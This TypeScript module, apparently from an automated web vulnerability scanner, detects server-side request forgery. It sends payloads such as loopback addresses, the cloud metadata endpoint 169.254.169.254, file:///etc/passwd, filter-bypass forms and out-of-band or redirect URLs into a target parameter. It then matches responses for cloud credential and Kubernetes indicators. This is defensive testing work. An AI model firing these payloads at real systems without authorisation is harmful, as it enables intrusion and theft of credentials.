import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';
import type { OOBServer } from '../../../tools/oob-server';
import { build_ssrf_bypass_payloads, build_redirect_ssrf_payload } from './ssrf-bypass';

export interface SSRFResult {
  detected: boolean;
  technique: 'direct' | 'bypass' | 'redirect' | 'oob' | 'none';
  confidence: number;
  payload: string | null;
  evidence_response: HttpResponse | null;
  cloud_indicators: string[];
}

export class SSRFDetector {
  constructor(
    private coordinator: RequestCoordinator,
    private agent_id: string,
    private oob: OOBServer | null = null,
  ) {}

  async detect(base: HttpRequest, url_param: string, baseline_value: string): Promise<SSRFResult> {
    // Direct SSRF (응답에 반사되는 경우)
    const direct_payloads = [
      'http://127.0.0.1/',
      'http://localhost/',
      'http://169.254.169.254/',
      'http://[::1]/',
      'http://0.0.0.0/',
      'file:///etc/passwd',
    ];
    for (const p of direct_payloads) {
      try {
        const resp = await this.send(base, url_param, p);
        const indicators = this.detect_cloud_indicators(resp.body);
        if (indicators.length > 0) {
          return {
            detected: true,
            technique: 'direct',
            confidence: 0.95,
            payload: p,
            evidence_response: resp,
            cloud_indicators: indicators,
          };
        }
        // 127.0.0.1 응답에서 "nginx/apache welcome" 등 내부 신호
        if (/nginx|apache|Welcome to|It works!|default page/i.test(resp.body) && p.includes('127.')) {
          return {
            detected: true,
            technique: 'direct',
            confidence: 0.8,
            payload: p,
            evidence_response: resp,
            cloud_indicators: [],
          };
        }
        // /etc/passwd 노출
        if (p.startsWith('file://') && /root:.*:0:0:/.test(resp.body)) {
          return {
            detected: true,
            technique: 'direct',
            confidence: 0.97,
            payload: p,
            evidence_response: resp,
            cloud_indicators: [],
          };
        }
      } catch {
        // ignore
      }
    }

    // 필터 우회 페이로드 (IP 진법 난독화 / nip.io / 파서 혼동).
    // 리터럴 127.0.0.1/localhost 는 차단되지만 난독화 형태는 통과하는 경우를 노린다.
    for (const p of build_ssrf_bypass_payloads()) {
      try {
        const resp = await this.send(base, url_param, p);
        const indicators = this.detect_cloud_indicators(resp.body);
        if (indicators.length > 0) {
          return {
            detected: true,
            technique: 'bypass',
            confidence: 0.9,
            payload: p,
            evidence_response: resp,
            cloud_indicators: indicators,
          };
        }
        if (/nginx|apache|Welcome to|It works!|default page/i.test(resp.body)) {
          return {
            detected: true,
            technique: 'bypass',
            confidence: 0.78,
            payload: p,
            evidence_response: resp,
            cloud_indicators: [],
          };
        }
      } catch {
        // ignore
      }
    }

    // OOB 기반 Blind SSRF
    if (this.oob) {
      const token = this.oob.issue_token();
      const oob_payloads = [
        token.http_url,
        `http://${token.dns_domain}/`,
        `http://${token.dns_domain}:${this.oob.config.http_port}/`,
      ];
      for (const p of oob_payloads) {
        try {
          await this.send(base, url_param, p);
          const cb = await this.oob.wait_for_callback(token.token, 8000);
          if (cb) {
            return {
              detected: true,
              technique: 'oob',
              confidence: 0.96,
              payload: p,
              evidence_response: null,
              cloud_indicators: [],
            };
          }
        } catch {
          // ignore
        }
      }

      // Redirect 기반 blind SSRF 가시화 (PortSwigger 2025 #3).
      // OOB URL이 내부 메타데이터로 302 리다이렉트하도록 유도 → 서버가 redirect를 따라가면
      // 내부 대상 콜백/도달이 발생한다. 여기서는 OOB 도달 자체로 redirect-following을 판별.
      const redirect_token = this.oob.issue_token();
      const redirect_payload = build_redirect_ssrf_payload(
        redirect_token.http_url,
        'http://169.254.169.254/latest/meta-data/',
      );
      try {
        await this.send(base, url_param, redirect_payload);
        const cb = await this.oob.wait_for_callback(redirect_token.token, 8000);
        if (cb) {
          return {
            detected: true,
            technique: 'redirect',
            confidence: 0.85,
            payload: redirect_payload,
            evidence_response: null,
            cloud_indicators: [],
          };
        }
      } catch {
        // ignore
      }
    }

    void baseline_value;
    return {
      detected: false,
      technique: 'none',
      confidence: 0,
      payload: null,
      evidence_response: null,
      cloud_indicators: [],
    };
  }

  private detect_cloud_indicators(body: string): string[] {
    const indicators: string[] = [];
    // AWS IMDS v1
    if (/ami-id|instance-id|instance-type|iam\/security-credentials/i.test(body))
      indicators.push('AWS_IMDS');
    // GCP metadata
    if (/projects\/[\w-]+\/zones\/|google-compute-metadata/i.test(body))
      indicators.push('GCP_METADATA');
    // Azure metadata
    if (/compute\s*:\s*\{|vmId/i.test(body)) indicators.push('AZURE_METADATA');
    // Kubernetes
    if (/kubernetes\.io\/serviceaccount|ca\.crt/i.test(body)) indicators.push('K8S_SA');
    return indicators;
  }

  private async send(base: HttpRequest, param: string, value: string): Promise<HttpResponse> {
    try {
      const url = new URL(base.url);
      if (url.searchParams.has(param) || base.method === 'GET') {
        url.searchParams.set(param, value);
        return this.coordinator.execute(this.agent_id, { ...base, url: url.toString() });
      }
    } catch {
      // fallthrough
    }
    let body = base.body ?? '';
    if (body.trim().startsWith('{')) {
      try {
        const obj = JSON.parse(body) as Record<string, unknown>;
        obj[param] = value;
        body = JSON.stringify(obj);
      } catch {
        // ignore
      }
    } else {
      const p = new URLSearchParams(body);
      p.set(param, value);
      body = p.toString();
    }
    return this.coordinator.execute(this.agent_id, { ...base, body });
  }
}
